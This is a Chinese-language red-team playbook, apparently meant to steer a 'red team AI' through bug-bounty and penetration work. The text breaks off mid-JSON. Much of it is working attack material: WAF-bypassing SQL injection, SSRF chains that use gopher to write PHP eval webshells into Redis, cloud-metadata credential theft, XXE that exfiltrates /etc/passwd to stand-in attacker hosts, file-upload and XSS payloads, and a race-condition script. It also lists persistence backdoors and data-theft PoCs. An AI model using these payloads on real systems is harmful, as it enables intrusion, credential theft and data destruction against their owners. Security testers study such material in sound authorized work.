# 红队安全测试优化流程 v2.0

## 📋 使用说明

- **工作模式**：用户提出测试需求 → 我给出测试计划 → 用户确认/修改 → 执行测试
- **适用场景**：SRC漏洞挖掘、红队攻防演练、安全评估
- **协作方式**：与红队AI配合，人工精测+工具辅助

---

## 一、信息收集模块（侦察阶段）

### 1.1 子域名与资产发现

**目标**：构建完整攻击面地图

**执行步骤**：

1. **主域名枚举**
    
    - 工具：`subfinder -d target.com -all -o subdomains.txt`
    - 工具：`amass enum -passive -d target.com -o amass_subs.txt`
    - 补充：证书透明度日志（[crt.sh](http://crt.sh/)）、搜索引擎语法
2. **存活性验证**
    
    - 工具：`cat subdomains.txt | httpx -o alive.txt -sc -title -tech-detect`
    - 输出：存活域名 + HTTP状态码 + 标题 + 技术栈
3. **企业关联资产**
    
    - 查询天眼查/企查查：子公司、控股公司
    - 提取关联域名和商标信息
    - 记录：这些资产通常防护较弱

**输出格式**：

```
域名              IP              端口    标题              指纹
api.target.com   1.2.3.4         443    API Gateway      Nginx/Spring
admin.old.com    5.6.7.8         8080   管理后台          ThinkPHP 5.0
```

---

### 1.2 IP与端口服务探测

**目标**：发现非标准服务和隐藏入口

**执行步骤**：

1. **DNS解析获取IP**
    
    - 工具：`cat alive.txt | dnsx -resp-only -o ips.txt`
2. **全端口扫描**
    
    - 工具：`nmap -p- --min-rate 10000 -iL ips.txt -oN fullscan.txt`
    - 重点关注：8080, 8000-9000, 3000-5000（开发端口）、数据库端口
3. **服务识别**
    
    - 工具：`nmap -sV -p <ports> -iL ips.txt`
    - 人工验证：访问非80/443端口的Web服务

**关键点**：

- 开发/测试环境端口往往无WAF保护
- Redis/MongoDB等中间件可能未授权访问

---

### 1.3 指纹识别与组件分析

**目标**：精准识别技术栈，匹配已知漏洞

**执行步骤**：

1. **自动化指纹识别**
    
    - 工具：`EHole finger -l alive.txt -json output.json`
    - 工具：Wappalyzer浏览器插件（手工补充）
2. **重点识别内容**：
    
    - Web服务器：Nginx/Apache/IIS版本
    - 开发语言：PHP/Java/Python
    - CMS/框架：WordPress/ThinkPHP/Spring/Laravel
    - 中间件：Shiro/Fastjson/Log4j/Struts2
    - WAF：云盾/安全狗/D盾/ModSecurity
3. **漏洞知识库匹配**
    
    - 根据指纹搜索公开POC（GitHub/ExploitDB）
    - 记录：框架版本 → 对应CVE编号 → 利用条件

**输出示例**：

```
目标：api.target.com
├─ Nginx 1.18.0
├─ Spring Boot 2.3.0 → CVE-2022-22965 (Spring4Shell)
├─ Fastjson 1.2.24 → 反序列化RCE
└─ 阿里云盾 WAF
```

---

### 1.4 敏感路径与文件探测

**目标**：发现备份文件、泄露信息、隐藏后台

**执行步骤**：

1. **字典扫描**
    
    - 工具：`dirsearch -u http://target.com -e php,jsp,asp,html -x 403,404`
    - 字典：常见后台路径、备份文件扩展名
2. **爬虫深度采集**
    
    - 工具：`katana -u http://target.com -d 5 -jc -o crawl.txt`
    - 目标：提取所有链接、表单、API端点
3. **敏感文件检测**
    
    - 工具：`nuclei -l alive.txt -t exposures/ -o sensitive.txt`
    - 手工验证：
        - `.git`泄露 → `GitHack`下载源码
        - `.DS_Store` → `ds_store_exp`提取目录结构
        - `robots.txt` / `sitemap.xml`
        - 备份文件：`.zip`, `.rar`, `.bak`, `.sql`
4. **JS文件深度分析**（关键步骤）
    
    - 提取所有JS文件：Burp Suite → Proxy History → Filter `*.js`
    - 工具辅助：`LinkFinder -i http://target.com -o results.html`
    - **手工审计重点**：
        
        ```javascript
        // 寻找API端点
        /api/, /v1/, /admin/, /internal/
        
        // 提取参数名
        data: { userId: 123, token: "xxx" }
        
        // 鉴权逻辑缺陷
        if (role === "admin") { /* 前端校验 */ }
        
        // 敏感信息
        const API_KEY = "sk-xxxxxxx"
        const DB_HOST = "10.0.0.5:3306"
        ```
        

**输出清单**：

- 后台地址列表
- API端点清单（含参数）
- 隐藏参数字典
- 泄露的敏感信息

---

## 二、漏洞发现模块（主动测试）

### 2.1 自动化快速筛查

**目标**：用工具覆盖通用漏洞

**执行步骤**：

1. **综合扫描**
    
    - 工具：`nuclei -l alive.txt -t cves/ -t vulnerabilities/ -severity high,critical`
    - 工具：已有fuzz工具和测试技能
2. **SQL注入快筛**
    
    - 工具：`sqlmap -m urls.txt --batch --random-agent --level 2`
    - 仅用于快速发现，**不依赖其自动化利用**
3. **XSS快筛**
    
    - 工具：`dalfox file urls.txt -o xss_results.txt`

**注意事项**：

- 扫描器结果必须人工验证
- 遇到WAF时，**停止自动化扫描，转手工测试**

---

### 2.2 JS与API精准测试

**目标**：从前端逻辑中挖掘后端漏洞

**测试流程**：

#### Step 1：提取API接口

从1.4步骤的JS文件中，整理出所有API端点：

```
POST /api/user/login
GET /api/user/info?userId=123
POST /api/order/create
DELETE /api/admin/deleteUser
```

#### Step 2：逐个接口测试

**A. 未授权访问测试**

- 清空所有Cookie/Token
- 直接请求接口，观察响应
- 案例：`GET /api/user/info?userId=1` 直接返回用户数据

**B. 越权测试（IDOR）**

- 水平越权：用户A的token访问用户B的数据
    
    ```
    GET /api/user/info?userId=999
    Cookie: token=<userA_token>
    ```
    
- 垂直越权：普通用户访问管理员接口
    
    ```
    POST /api/admin/deleteUser
    Cookie: token=<normal_user_token>
    Body: {"userId": 1}
    ```
    

**C. HTTP方法篡改**

- 测试矩阵：
    
    ```
    原请求: POST /api/user/update
    尝试: GET /api/user/update?id=1&name=hacker
    尝试: PUT /api/user/update
    尝试: DELETE /api/user/1
    ```
    

**D. 参数污染与边界值**

- 测试Payload：
    
    ```
    pageSize=-1          # 返回全量数据
    pageSize=999999      # DoS或全量泄露
    userId=0 / userId=-1 # 特殊用户
    price=-100           # 负数金额
    ```
    

**E. 参数爆破**

- 从JS中提取参数名但不知取值时：
    
    ```
    POST /api/internal/debug
    Body: {"action": "?"}  # 字典爆破action值
    ```
    

**测试工具**：

- Burp Suite Repeater（单个请求精细测试）
- Burp Intruder（参数爆破、越权批量测试）

---

### 2.3 逻辑漏洞深度挖掘

**目标**：发现业务流程缺陷

#### 2.3.1 多步骤流程绕过

**测试方法论**：

1. **绘制状态流转图**
    
    ```
    注册流程：
    Step1: 输入手机号 → 发送验证码
    Step2: 提交验证码 → 验证通过
    Step3: 设置密码 → 注册完成
    ```
    
2. **攻击点测试**：
    
    - **跳过中间步骤**：直接抓取Step3的请求，修改手机号为他人号码
    - **重放旧凭证**：用过期的验证码/Token尝试继续流程
    - **替换关键标识**：
        
        ```
        Step2请求: {"mobile": "138xxxx", "code": "1234"}
        攻击: {"mobile": "目标号码", "code": "自己的验证码"}
        ```
        

**典型场景**：

- 找回密码：验证码发给A，重置B的密码
- 优惠券：领取后修改绑定账号ID
- 实名认证：提交他人身份证照片

---

#### 2.3.2 并发与条件竞争

**工具准备**：

- Burp Suite → Turbo Intruder
- 或Burp Intruder → Null payloads模式（设置线程50+）

**测试场景**：

**A. 优惠券/红包重复使用**

```
操作：领取优惠券 → 创建订单 → 使用优惠券
测试：并发发送100次"使用优惠券"请求
预期漏洞：优惠券被多次抵扣，只扣减一次库存
```

**B. 余额/积分并发提现**

```
账户余额：100元
操作：同时发送10次"提现100元"请求
预期漏洞：生成10笔提现记录，但余额只扣减一次
```

**C. 限购绕过**

```
商品限购1件
测试：并发提交10次加入购物车
预期漏洞：购物车出现10件相同商品
```

**D. 文件上传竞态**

```
1. 上传shell.php
2. 服务端处理流程：保存 → 安全检查 → 删除/重命名
3. 在"保存"和"删除"之间的时间窗口，并发访问shell.php
4. 抢在删除前执行恶意代码
```

**Burp Turbo Intruder脚本模板**：

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=50,
                          requestsPerConnection=100,
                          pipeline=False)
    
    # 读取基础请求
    request = '''POST /api/coupon/use HTTP/1.1
Host: target.com
Cookie: session=xxxxx

couponId=12345'''
    
    # 并发发送100次
    for i in range(100):
        engine.queue(request)
```

---

#### 2.3.3 业务限制绕过

**A. 验证码缺陷**

- **可重复使用**：验证一次后不失效，记录下来反复用
- **响应包泄露**：`{"code": 200, "verifyCode": "1234"}`
- **空值绕过**：`code=` 或 `code=null`
- **时间窗口**：验证码300秒有效，爆破速度足够快可穷举
- **图形验证码**：识别率测试（非完全破解，评估其抗爆破能力）

**B. 用户枚举**  
测试不同输入的响应差异：

```
手机号A（已注册）: "密码错误"
手机号B（未注册）: "用户不存在"
手机号C（已注册）: "已发送验证码"
→ 可遍历获取注册用户列表
```

**C. 价格/金额篡改**

- **场景**：前端JS加密价格参数
    
    ```javascript
    // 前端代码
    let price = 99.99;
    let encrypted = Base64.encode(price);
    // 发送: encPrice=OTkuOTk=
    ```
    
- **攻击**：逆向加密逻辑 → 构造 `price=0.01` → 重新加密 → 替换参数

**D. 状态参数篡改**

```
订单状态: {"orderId": 123, "status": 0}
0=待支付, 1=已支付, 2=已发货
测试：直接修改status=2，看是否不付款直接发货
```

---

## 三、漏洞验证模块（精准确认）

### 3.1 SQL注入手工验证

**背景**：WAF存在时，自动化工具失效，需要手工绕过

#### 基础判断

```
1. 数字型注入
原始: ?id=1
测试: ?id=1' → 报错
测试: ?id=1 and 1=1 → 正常
测试: ?id=1 and 1=2 → 异常

2. 字符型注入
原始: ?name=admin
测试: ?name=admin
```

---

### 3.1 SQL注入手工验证（续）

#### 基础判断（续）

```
2. 字符型注入
原始: ?name=admin
测试: ?name=admin' → 报错
测试: ?name=admin' and '1'='1 → 正常
测试: ?name=admin' and '1'='2 → 异常
```

#### WAF绕过技巧库

**A. 注释符混淆**

```sql
-- 标准Payload
?id=1 union select 1,2,3

-- 绕过姿势
?id=1/*!union*//*!select*/1,2,3
?id=1/**/union/**/select/**/1,2,3
?id=1%23%0Aunion%23%0Aselect%23%0A1,2,3  (换行符)
```

**B. 大小写与双写**

```sql
?id=1 UnIoN SeLeCt 1,2,3
?id=1 ununionion selselectect 1,2,3  (WAF过滤一次后变正常)
```

**C. 编码绕过**

```sql
-- URL编码
?id=1%20union%20select

-- 十六进制编码
?id=0x61646d696e  (admin的hex)

-- Unicode编码
?id=1%u0075nion%u0073elect
```

**D. 等价函数替换**

```sql
-- 空格替换
/**/  %09  %0a  %0b  %0c  %0d  %a0  +

-- 逻辑符替换
and → &&
or → ||
= → like

-- 函数替换
substring() → substr() → mid()
ascii() → hex() → bin()
```

**E. 内联注释**

```sql
?id=1/*!50000union*//*!50000select*/1,2,3
解释：MySQL版本 >= 5.00.00 时执行注释内代码
```

#### 无回显注入（Blind SQL Injection）

**A. 布尔盲注**

```sql
-- 判断数据库名长度
?id=1' and length(database())=8--+
→ 正常响应则长度为8

-- 逐字符爆破
?id=1' and ascii(substr(database(),1,1))>97--+
→ 二分法缩小范围
```

**B. 时间盲注**

```sql
-- MySQL
?id=1' and if(1=1,sleep(5),0)--+

-- 绕过WAF
?id=1' and if(length(database())>5,benchmark(5000000,md5('a')),0)--+
```

**C. DNS外带（Out-of-Band）**

```sql
-- Windows + MySQL (load_file + UNC路径)
?id=1' and load_file(concat('\\\\',(select database()),'.your.dnslog.cn\\abc'))--+

-- 监控dnslog.cn，查看子域名请求
解析到: testdb.your.dnslog.cn → 数据库名=testdb
```

**工具辅助**：

- DNSLog平台：[dnslog.cn](http://dnslog.cn/) / [ceye.io](http://ceye.io/)
- Burp Collaborator (专业版)

#### 二次注入验证

```
场景：注册时插入Payload，个人中心展示时触发

Step1: 注册用户名 → admin'--
Step2: 后端存储 → admin'--
Step3: 查询用户信息 → SELECT * FROM users WHERE name='admin'--'
→ 注释符生效，可能绕过密码验证
```

---

### 3.2 SSRF手工验证与深度利用

#### 发现SSRF入口

常见功能点：

- 远程图片加载：`?image_url=http://`
- 文件下载代理：`?file=http://`
- URL导入：`?import_url=http://`
- Webhook回调：`?callback=http://`

#### 基础验证

```
测试Payload: ?url=http://your.dnslog.cn
→ 检查dnslog是否收到请求
```

#### 协议与编码绕过

**A. 协议探测**

```
file:///etc/passwd
dict://127.0.0.1:6379/info
gopher://127.0.0.1:6379/_<Redis命令>
```

**B. IP地址混淆**

```
127.0.0.1 的等价形式：
- 八进制：0177.0.0.1
- 十六进制：0x7f.0x0.0x0.0x1
- 十进制整数：2130706433
- IPv6：[::1] / [::ffff:127.0.0.1]
- 短地址：127.1
```

**C. 域名绕过**

```
-- 黑名单绕过localhost
@127.0.0.1       (URL解析差异)
127。0。0。1     (Unicode句号)
localtest.me     (公共解析到127.0.0.1)
127.0.0.1.xip.io (通配符DNS)
```

**D. 跳转绕过**

```
在自己服务器上放置302跳转：
http://your.com/redirect.php
→ 302跳转到 http://127.0.0.1:6379

Nginx配置示例：
location /redir {
    return 302 http://169.254.169.254/latest/meta-data/;
}
```

#### 攻击内网服务

**A. 端口扫描**

```python
# 批量测试内网IP段
for ip in range(1, 255):
    test_url = f"http://192.168.1.{ip}:80"
    # 通过响应时间/内容判断端口开放
```

**B. 攻击云元数据**

```
AWS: http://169.254.169.254/latest/meta-data/iam/security-credentials/
Azure: http://169.254.169.254/metadata/instance?api-version=2021-02-01
阿里云: http://100.100.100.200/latest/meta-data/
```

**C. Redis未授权访问（Gopher协议）**

```
目标：利用SSRF写入Webshell

Step1: 构造Redis命令
config set dir /var/www/html/
config set dbfilename shell.php
set x "<?php @eval($_POST['cmd']);?>"
save

Step2: 转换为Gopher协议
gopher://127.0.0.1:6379/_
*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0ax%0d%0a$30%0d%0a<?php @eval($_POST['cmd']);?>%0d%0a
*1%0d%0a$4%0d%0asave%0d%0a

Step3: URL编码两次（部分WAF需要）
```

**D. FastCGI攻击（Gopher）**

```
目标：通过9000端口的PHP-FPM执行命令
工具：Gopherus
生成Payload: python gopherus.py --exploit fastcgi
```

#### CRLF注入增强SSRF

```
场景：SSRF点允许控制HTTP头

Payload:
?url=http://127.0.0.1:6379/%0d%0aset%20x%20"webshell"%0d%0asave%0d%0a

解析后：
GET /<CRLF>
set x "webshell"<CRLF>
save<CRLF>
 HTTP/1.1
```

---

### 3.3 文件上传深度测试

#### 绕过策略矩阵

**A. 扩展名绕过**

```
PHP系：php3, php4, php5, phtml, pht, phps, phar
ASP系：asa, cer, cdx
JSP系：jspx, jspf

Windows特性：
shell.php.      (结尾加点)
shell.php::$DATA (NTFS流)
shell.php%20    (结尾空格，IIS会自动去除)

大小写：sHeLl.PhP
双扩展名：shell.php.jpg (部分Apache配置会按第一个后缀解析)
```

**B. MIME类型伪造**

```
抓包修改：
Content-Type: image/jpeg
(但实际上传PHP代码)
```

**C. 文件头伪造**

```
在恶意代码前加入图片魔术头：

GIF89a
<?php @eval($_POST['cmd']);?>

或

BMP文件头 (BM) + PHP代码
```

**D. 图片马（配合文件包含）**

```
制作：
copy normal.jpg /b + shell.php /a webshell.jpg

配合LFI使用：
?file=uploads/webshell.jpg
(需要服务端将jpg当PHP执行，或有其他解析漏洞)
```

**E. .htaccess覆盖解析规则**

```
上传.htaccess文件：
AddType application/x-httpd-php .jpg

然后上传jpg文件，Apache会当PHP执行
```

**F. 条件竞争**

```python
# 利用思路
import requests
import threading

def upload():
    files = {'file': open('shell.php', 'rb')}
    requests.post('http://target.com/upload.php', files=files)

def access():
    for i in range(1000):
        r = requests.get('http://target.com/uploads/shell.php')
        if '<?php' not in r.text:
            print(f"[+] 成功执行! 第{i}次尝试")
            break

# 并发执行
threading.Thread(target=upload).start()
threading.Thread(target=access).start()
```

#### 解析漏洞利用

**A. IIS 6.0 解析漏洞**

```
/test.asp/shell.jpg  → 当作ASP解析
/test.asp;shell.jpg  → 当作ASP解析
```

**B. Nginx 解析漏洞**

```
上传: shell.jpg
访问: /uploads/shell.jpg/x.php
(Nginx误认为x.php是路径，将shell.jpg当PHP解析)

前提：PHP配置 cgi.fix_pathinfo=1
```

**C. Apache 从右向左解析**

```
上传: shell.php.xxx (xxx是不认识的后缀)
Apache从右往左找到第一个认识的后缀 .php → 按PHP执行
```

---

### 3.4 XSS手工验证（Bypass WAF）

#### 闭合标签测试

```html
<!-- 输入点在标签属性中 -->
原始: <input value="USER_INPUT">
Payload: "><script>alert(1)</script>

<!-- 输入点在JS变量中 -->
原始: <script>var name="USER_INPUT";</script>
Payload: ";alert(1);//
```

#### 编码绕过

```javascript
// HTML实体编码
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;">

// Unicode编码
<script>\u0061\u006c\u0065\u0072\u0074(1)</script>

// Base64
<img src=x onerror="eval(atob('YWxlcnQoMSk='))">

// JSFuck (极端混淆)
[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]...]
```

#### 事件处理器变种

```html
<!-- 鼠标事件 -->
<img src=x onmouseover=alert(1)>
<body onload=alert(1)>

<!-- 其他事件 -->
<svg onload=alert(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
```

#### 无括号调用

```javascript
// 绕过对 () 的过滤
<script>onerror=alert;throw 1</script>
<script>{onerror=alert}throw 1</script>
```

#### DOM型XSS

```javascript
// 源码分析
location.href = decodeURIComponent(window.location.hash);

// 利用
http://target.com/#javascript:alert(1)
```

---

### 3.5 XXE手工测试

#### 基础Payload

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>
  <data>&xxe;</data>
</root>
```

#### 无回显XXE（Out-of-Band）

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://your.dnslog.cn/xxe">
  %xxe;
]>
```

#### 读取文件外带

```xml
<!-- 攻击者服务器上的 evil.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://your.server/?data=%file;'>">
%eval;
%exfil;

<!-- 受害者请求 -->
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://your.server/evil.dtd">
  %xxe;
]>
```

---

## 四、综合绕过技术库

### 4.1 WAF识别与指纹

```bash
# 工具识别
wafw00f http://target.com

# 手工识别
- 触发拦截页面，查看特征字符串
- 查看响应头：Server, X-Powered-By
- 测试Payload: ' or 1=1--
  观察拦截页面样式（云盾/安全狗特征明显）
```

### 4.2 通用绕过思路

#### A. 分块传输绕过

```http
POST /api/test HTTP/1.1
Host: target.com
Transfer-Encoding: chunked

5
' or 
3
1=1
2
--
0
```

#### B. 参数污染（HPP）

```
?id=1&id=' or 1=1--
(不同中间件取第一个/最后一个/拼接)
```

#### C. 协议层绕过

```http
# HTTP走私
Content-Length: 50
Transfer-Encoding: chunked

0

POST /admin HTTP/1.1
...
```

#### D. 字符集绕过

```http
Content-Type: application/json; charset=ibm037

(使用EBCDIC编码发送Payload，部分WAF不解析)
```

#### E. 白名单利用

```
绕过IP限制：
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
Client-IP: 127.0.0.1
```

---

### 4.3 针对性WAF绕过手册

#### 安全狗绕过

```sql
-- SQL注入
' /*!union*/ /*!select*/ 1,2,3--+
' and extractvalue(1,concat(0x7e,database()))--+

-- 文件上传
文件名: shell.php%00.jpg (截断)
Content-Type: image/jpeg
```

#### 阿里云盾绕过

```sql
-- 使用内联注释版本号
'/*!50000union*//*!50000select*/1,2,3--+

-- 双重URL编码
%2527%252520union%252520select
```

#### ModSecurity绕过

```sql
-- 利用规则盲区
' and (select 1 from (select count(*),concat((select database()),0x7e,floor(rand(0)*2))x from information_schema.tables group by x)a)--+
```

---

## 五、测试报告生成规范

### 5.1 漏洞报告模板

````markdown
# 漏洞报告

## 基本信息
- **漏洞类型**: SQL注入
- **危害等级**: 高危
- **发现时间**: 2025-01-XX
- **影响范围**: api.target.com

## 漏洞详情
**URL**: http://api.target.com/user/detail?id=1
**参数**: id
**漏洞成因**: 未对用户输入进行过滤，直接拼接SQL查询

## 复现步骤
1. 访问 `http://api.target.com/user/detail?id=1'`
2. 观察返回SQL报错信息
3. 使用Payload: `id=1' union select 1,database(),user()--+`
4. 成功获取数据库名和当前用户

## POC代码
```http
GET /user/detail?id=1%27%20union%20select%201,database(),user()--+ HTTP/1.1
Host: api.target.com
Cookie: session=xxxxx
```

````

## 响应截图

[附上关键响应截图]

## 影响范围

- 可获取数据库所有数据
- 可读取服务器文件
- 可能获取服务器权限（通过写入Webshell）

## 修复建议

1. 使用参数化查询（预编译语句）
2. 对用户输入进行严格过滤和转义
3. 最小权限原则：数据库用户不应有FILE权限
4. 部署Web应用防火墙

## 参考链接

- OWASP SQL Injection: [https://owasp.org/www-community/attacks/SQL_Injection](https://owasp.org/www-community/attacks/SQL_Injection)

---

### 5.2 测试链路记录格式

```json
{
  "session_id": "20250115_143022",
  "target": "api.target.com",
  "test_records": [
    {
      "timestamp": "2025-01-15T14:30:25Z",
      "phase": "信息收集",
      "action": "子域名枚举",
      "tool": "subfinder",
      "result": ["api.target.com", "admin.target.com", "test.target.com"],
      "duration": 45.2
    },
    {
      "timestamp": "2025-01-15T14:35:10Z",
      "phase": "漏洞发现",
      "action": "SQL注入测试",
      "target_url": "http://api.target.com/user/detail?id=1",
      "payload": "1' union select 1,2,3--+",
      "request": "GET /user/detail?id=1%27%20union%20select%201,2,3--+ HTTP/1.1\nHost: api.target.com",
      "response_code": 200,
      "response_preview": "user_id: 1, username: 2, email: 3",
      "vuln_confirmed": true,
      "severity": "HIGH"
    }
  ],
  "vulnerabilities_summary": {
    "critical": 0,
    "high": 3,
    "medium": 7,
    "low": 5,
    "info": 12
  }
}
```

---

### 5.3 攻击面评分系统

根据以下维度对每个资产进行评分，优先测试高分目标：

```python
评分规则 = {
    "资产类型": {
        "API接口": 10,
        "管理后台": 9,
        "主站": 7,
        "静态资源": 2
    },
    "指纹特征": {
        "存在已知高危组件": 10,
        "过时框架版本": 8,
        "敏感路径泄露": 7,
        "无明显漏洞": 3
    },
    "访问控制": {
        "无需认证": 10,
        "弱口令": 9,
        "需要登录": 5
    },
    "WAF状态": {
        "无WAF": 10,
        "WAF规则宽松": 7,
        "严格WAF": 3
    },
    "业务重要性": {
        "支付/交易": 10,
        "用户数据": 8,
        "内部系统": 7,
        "公开信息": 3
    }
}

总分 = 各维度得分之和
优先级: 总分 >= 40 → 高优先级
        30-39 → 中优先级
        < 30 → 低优先级
```

**输出示例**：

```
攻击面排序：
1. admin.target.com:8080 [评分:48] - 管理后台+ThinkPHP 5.0+无WAF+弱口令
2. api.target.com [评分:42] - API接口+Fastjson 1.2.24+无需认证
3. pay.target.com [评分:38] - 支付系统+需登录+有WAF
...
```

---

## 六、测试工作流（标准化流程）

### 6.1 单目标完整测试流程

```
┌─────────────────────────────────────────┐
│ 阶段1: 信息收集 (30-60分钟)              │
├─────────────────────────────────────────┤
│ 1. 子域名枚举 → 获得50+子域              │
│ 2. 存活探测 → 筛选出20个存活站点         │
│ 3. 端口扫描 → 发现3个非标准端口服务      │
│ 4. 指纹识别 → 标记5个高危组件           │
│ 5. 敏感路径 → 发现2个.git泄露           │
│ 6. JS分析 → 提取100+API端点             │
│ 7. 攻击面评分 → 生成优先级列表          │
└─────────────────────────────────────────┘
           ↓
┌─────────────────────────────────────────┐
│ 阶段2: 自动化快筛 (1-2小时)             │
├─────────────────────────────────────────┤
│ 1. nuclei扫描 → 发现3个CVE漏洞          │
│ 2. 目录爆破 → 找到后台地址              │
│ 3. 参数fuzz → 识别5个可疑注入点         │
│ 4. 结果人工验证 → 确认2个真实漏洞       │
└─────────────────────────────────────────┘
           ↓
┌─────────────────────────────────────────┐
│ 阶段3: 手工精测 (3-5小时)               │
├─────────────────────────────────────────┤
│ 优先级1: admin后台                       │
│  - 弱口令测试 → 发现admin/admin123      │
│  - 越权测试 → 发现可删除任意用户        │
│  - 文件上传 → 绕过限制getshell          │
│                                          │
│ 优先级2: API接口                         │
│  - 100个端点逐一测试                    │
│  - 发现15个未授权访问                   │
│  - 发现3个IDOR越权                      │
│  - 发现1个SQL注入（时间盲注）           │
│                                          │
│ 优先级3: 业务逻辑                        │
│  - 注册流程测试 → 验证码重放            │
│  - 支付流程测试 → 金额篡改              │
│  - 优惠券测试 → 并发重复使用            │
└─────────────────────────────────────────┘
           ↓
┌─────────────────────────────────────────┐
│ 阶段4: 深度利用 (可选)                   │
├─────────────────────────────────────────┤
│ - 内网渗透（通过SSRF）                   │
│ - 权限提升                               │
│ - 持久化后门                             │
│ - 数据窃取POC                            │
└─────────────────────────────────────────┘
           ↓
┌─────────────────────────────────────────┐
│ 阶段5: 报告生成 (1小时)                 │
├─────────────────────────────────────────┤
│ - 漏洞去重整理                           │
│ - 编写复现步骤                           │
│ - 生成POC代码                            │
│ - 提交SRC平台                            │
└─────────────────────────────────────────┘
```

---

### 6.2 多目标批量测试策略

当面对多个目标时（如SRC所有资产），采用"广度优先+深度精挖"策略：

**第一轮：广度覆盖（2-3天）**

```
对所有目标执行：
- 子域名收集
- 端口扫描
- 自动化工具扫描
- 提取所有API端点

输出：资产清单 + 攻击面评分表
```

**第二轮：深度精挖（持续）**

```
按评分排序，逐个目标进行手工测试
每个目标分配：
- 高优先级: 4-6小时
- 中优先级: 2-3小时
- 低优先级: 1小时或跳过
```

**持续监控**

```
- 定期重新子域名枚举（每周）
- 监控目标更新（新功能上线）
- 跟踪公开漏洞（CVE/GitHub）
```

---

## 七、工具箱速查

### 7.1 信息收集工具链

```bash
# 子域名
subfinder -d target.com -all -o subs.txt
amass enum -passive -d target.com -o amass.txt
assetfinder --subs-only target.com

# 存活探测
cat subs.txt | httpx -o alive.txt -sc -title -tech-detect -follow-redirects

# 端口扫描
nmap -p- --min-rate 10000 -iL ips.txt
masscan -p1-65535 -iL ips.txt --rate=10000

# 指纹识别
EHole finger -l alive.txt
whatweb -i alive.txt

# 目录爆破
dirsearch -l alive.txt -e php,jsp,asp -x 403,404
ffuf -w wordlist.txt -u https://target.com/FUZZ

# 爬虫
katana -u https://target.com -d 5 -jc -kf all
gospider -s https://target.com -d 3 -c 10

# JS分析
cat alive.txt | subjs | tee js_files.txt
python3 LinkFinder.py -i https://target.com -o results.html
```

### 7.2 漏洞扫描工具链

```bash
# 综合扫描
nuclei -l targets.txt -t cves/ -t vulnerabilities/ -severity high,critical

# SQL注入
sqlmap -m urls.txt --batch --random-agent --level 2 --risk 2

# XSS
dalfox file urls.txt -o xss.txt
kxss < urls.txt | tee xss_params.txt

# SSRF
python3 ssrfmap.py -r request.txt -p url -m readfiles

# 敏感信息
trufflehog git https://github.com/target/repo --json
gitleaks detect --source . -v
```

### 7.3 手工测试工具

```
Burp Suite Professional - 拦截/重放/爆破/插件生态
- 插件推荐: 
  - Autorize (越权测试)
  - Turbo Intruder (并发测试)
  - JS Link Finder (JS分析)
  - Upload Scanner (文件上传)

HackBar - 浏览器插件，快速修改请求

Postman - API测试

SQLMap Tamper Scripts - WAF绕过脚本库
```

---

## 八、协作模式与输出规范

### 8.1 与红队AI的协作流程

**用户提出需求示例**：

> "测试 [target.com](http://target.com/)，重点关注后台和API"

**我的标准响应**：

```markdown
## 测试计划

### 目标
- 主域名: target.com
- 重点: 后台系统 + API接口

### 执行步骤
1. 信息收集阶段（预计1小时）
   - 子域名枚举（subfinder + amass）
   - 识别后台地址（字典爆破 + JS文件分析）
   - 提取所有API端点（爬虫 + JS审计）

2. 后台测试阶段（预计2小时）
   - 弱口令爆破（常见账号密码）
   - 未授权访问测试
   - 越权测试（横向+纵向）
   - 文件上传漏洞

3. API测试阶段（预计3小时）
   - 逐个端点测试未授权访问
   - IDOR越权测试
   - SQL注入（重点时间盲注）
   - 参数污染与边界值

4. 报告生成（预计30分钟）
   - 整理漏洞清单
   - 编写POC
   - 生成JSON测试链路

### 预期产出
- 高危漏洞: 2-5个
- 中危漏洞: 5-10个
- 完整测试报告

是否执行此计划？还是需要调整？
```

**用户确认后**：

```
开始执行... (实时输出进展)

[信息收集] 子域名枚举完成，发现23个子域
[信息收集] 识别到后台地址: admin.target.com:8080
[信息收集] 提取到87个API端点
[漏洞测试] 发现弱口令: admin/admin123
[漏洞测试] 发现越权漏洞: /api/user/delete 可删除任意用户
...

测试完成，生成报告中...
```

---

### 8.2 输出格式规范

**简要进展输出**（测试过程中）

```
[阶段] 动作 - 结果
```

**详细漏洞输出**（发现漏洞时）

```markdown
## 发现漏洞：SQL注入

**URL**: http://api.target.com/user?id=1
**类型**: SQL注入（时间盲注）
**等级**: 高危

**Payload**:
```

id=1' and if(1=1,sleep(5),0)--+

```
**验证**:
- 正常请求响应时间: 0.2s
- 注入Payload响应时间: 5.2s
- 确认存在SQL注入

**下一步**:
已确认漏洞存在，是否需要：
1. 继续提取数据库信息
2. 编写自动化脚本
3. 仅记录并继续测试其他目标
```

---

### 8.3 测试链路导出

每次测试结束后，自动生成JSON格式的完整测试链路：

```json
{
  "session_id": "20250115_session01",
  "target": "target.com",
  "start_time": "2025-01-15T10:00:00Z",
  "end_time": "2025-01-15T16:30:00Z",
  "total_duration": "6.5 hours",
  
  "recon_phase": {
    "subdomains_found": 23,
    "alive_hosts": 18,
    "open_ports": 45,
    "fingerprints": {
      "admin.target.com": ["ThinkPHP 5.0", "Nginx 1.14", "No WAF"],
      "api.target.com": ["Spring Boot 2.3", "Fastjson 1.2.24"]
    },
    "api_endpoints": 87,
    "sensitive_files": [".git", "backup.sql"]
  },
  
  "vulnerabilities": [
    {
      "id": "VULN-001",
      "type": "SQL Injection",
      "severity": "HIGH",
      "url": "http://api.target.com/user?id=1",
      "payload": "1' and if(1=1,sleep(5),0)--+",
      "request": "GET /user?id=1%27%20and%20if... HTTP/1.1",
      "response_time": "5.2s",
      "poc": "见附件",
      "status": "已确认"
    },
    {
      "id": "VULN-002",
      "type": "IDOR",
      "severity": "HIGH",
      "url": "http://api.target.com/user/delete",
      "description": "可删除任意用户",
